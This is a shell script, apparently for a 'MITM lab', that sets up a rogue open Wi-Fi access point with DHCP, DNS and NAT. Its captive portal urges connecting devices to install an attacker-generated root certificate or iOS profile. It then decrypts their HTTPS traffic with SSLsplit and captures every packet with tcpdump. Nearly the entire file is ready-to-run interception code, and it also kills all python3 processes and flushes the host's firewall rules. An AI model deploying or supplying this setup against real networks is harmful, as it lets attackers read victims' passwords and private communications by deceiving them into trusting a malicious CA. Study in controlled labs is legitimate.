#!/usr/bin/env sh

# --- Interfaces ---
AP_INTERFACE="wlp0s20f0u2"
INTERNET_INTERFACE="wlo1"
AP_IP="192.168.50.1"
SSL_PORT="10443"

# --- Directories ---
LAB_DIR="/tmp/mitm-lab"
CERT_DIR="$LAB_DIR/certs"
PORTAL_DIR="$LAB_DIR/portal"
LOG_DIR="$LAB_DIR/logs"
PCAP_FILE="$LOG_DIR/packets.pcap"

mkdir -p $CERT_DIR $PORTAL_DIR $LOG_DIR $LOG_DIR/ssl-data

# --- Cleanup ---
sudo pkill hostapd
sudo pkill dnsmasq
sudo pkill sslsplit
sudo pkill python3
sudo pkill tcpdump
sudo iptables -F
sudo iptables -t nat -F

# --- Configure AP ---
sudo ip link set $AP_INTERFACE down
sudo ip addr flush dev $AP_INTERFACE
sudo ip addr add $AP_IP/24 dev $AP_INTERFACE
sudo ip link set $AP_INTERFACE up

# --- hostapd ---
cat <<EOF > $LAB_DIR/hostapd.conf
interface=$AP_INTERFACE
driver=nl80211
ssid=LabTestWiFi
hw_mode=g
channel=6
auth_algs=1
wmm_enabled=1
EOF
sudo hostapd $LAB_DIR/hostapd.conf > $LOG_DIR/hostapd.log 2>&1 &

sleep 2

# --- dnsmasq (DHCP + DNS) ---
cat <<EOF > $LAB_DIR/dnsmasq.conf
interface=$AP_INTERFACE
dhcp-range=192.168.50.10,192.168.50.100,12h
dhcp-option=3,$AP_IP
dhcp-option=6,$AP_IP
address=/captive.lab/$AP_IP
EOF
sudo dnsmasq -C $LAB_DIR/dnsmasq.conf > $LOG_DIR/dnsmasq.log 2>&1 &

# --- Enable routing & NAT ---
sudo sysctl -w net.ipv4.ip_forward=1
sudo iptables -t nat -A POSTROUTING -o $INTERNET_INTERFACE -j MASQUERADE

# --- Certificates ---
cd $CERT_DIR
openssl genrsa -out ca.key 2048
openssl req -x509 -new -nodes -key ca.key -sha256 -days 3650 \
  -out ca.crt -subj "/C=US/ST=Lab/L=Lab/O=MITM Lab/CN=MITM Secure Two Root CA"
openssl x509 -in ca.crt -outform DER -out ca.cer

# --- Captive portal ---
cp $CERT_DIR/ca.cer $PORTAL_DIR/
cat <<EOF > $PORTAL_DIR/index.html
<html>
<head><title>Lab WiFi Portal</title></head>
<body>
<h2>Lab WiFi Network</h2>
<p>Install certificate to continue:</p>
<a href="ca.cer">Install Certificate (.cer)</a><br>
<a href="ca.mobileconfig">Install Profile (.mobileconfig)</a>
</body>
</html>
EOF

# iOS captive portal trigger
echo "Success" > $PORTAL_DIR/hotspot-detect.html

# --- Optional mobileconfig ---
cat <<EOF > $PORTAL_DIR/ca.mobileconfig
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN">
<plist version="1.0">
<dict>
<key>PayloadContent</key>
<array>
  <dict>
    <key>PayloadType</key><string>com.apple.security.root</string>
    <key>PayloadDisplayName</key><string>Lab MITM Root CA</string>
    <key>PayloadIdentifier</key><string>lab.mitm.ca</string>
    <key>PayloadUUID</key><string>$(uuidgen)</string>
    <key>PayloadVersion</key><integer>1</integer>
    <key>PayloadCertificateFileName</key><string>ca.cer</string>
  </dict>
</array>
<key>PayloadType</key><string>Configuration</string>
<key>PayloadIdentifier</key><string>lab.mitm.profile</string>
<key>PayloadUUID</key><string>$(uuidgen)</string>
<key>PayloadVersion</key><integer>1</integer>
</dict>
</plist>
EOF

# --- Start portal webserver ---
cd $PORTAL_DIR
sudo python3 -m http.server 80 > $LOG_DIR/webserver.log 2>&1 &

# --- Redirect traffic ---
sudo iptables -t nat -A PREROUTING -i $AP_INTERFACE -p tcp --dport 80 -j REDIRECT --to-port 80
sudo iptables -t nat -A PREROUTING -i $AP_INTERFACE -p tcp --dport 443 -j REDIRECT --to-port $SSL_PORT

# --- Start SSLsplit ---
sudo sslsplit -k $CERT_DIR/ca.key -c $CERT_DIR/ca.crt \
-l $LOG_DIR/connections.log -S $LOG_DIR/ssl-data \
https 0.0.0.0 $SSL_PORT

# --- Start packet capture ---
sudo tcpdump -i $AP_INTERFACE -w $PCAP_FILE &

# --- Dashboard (optional) ---
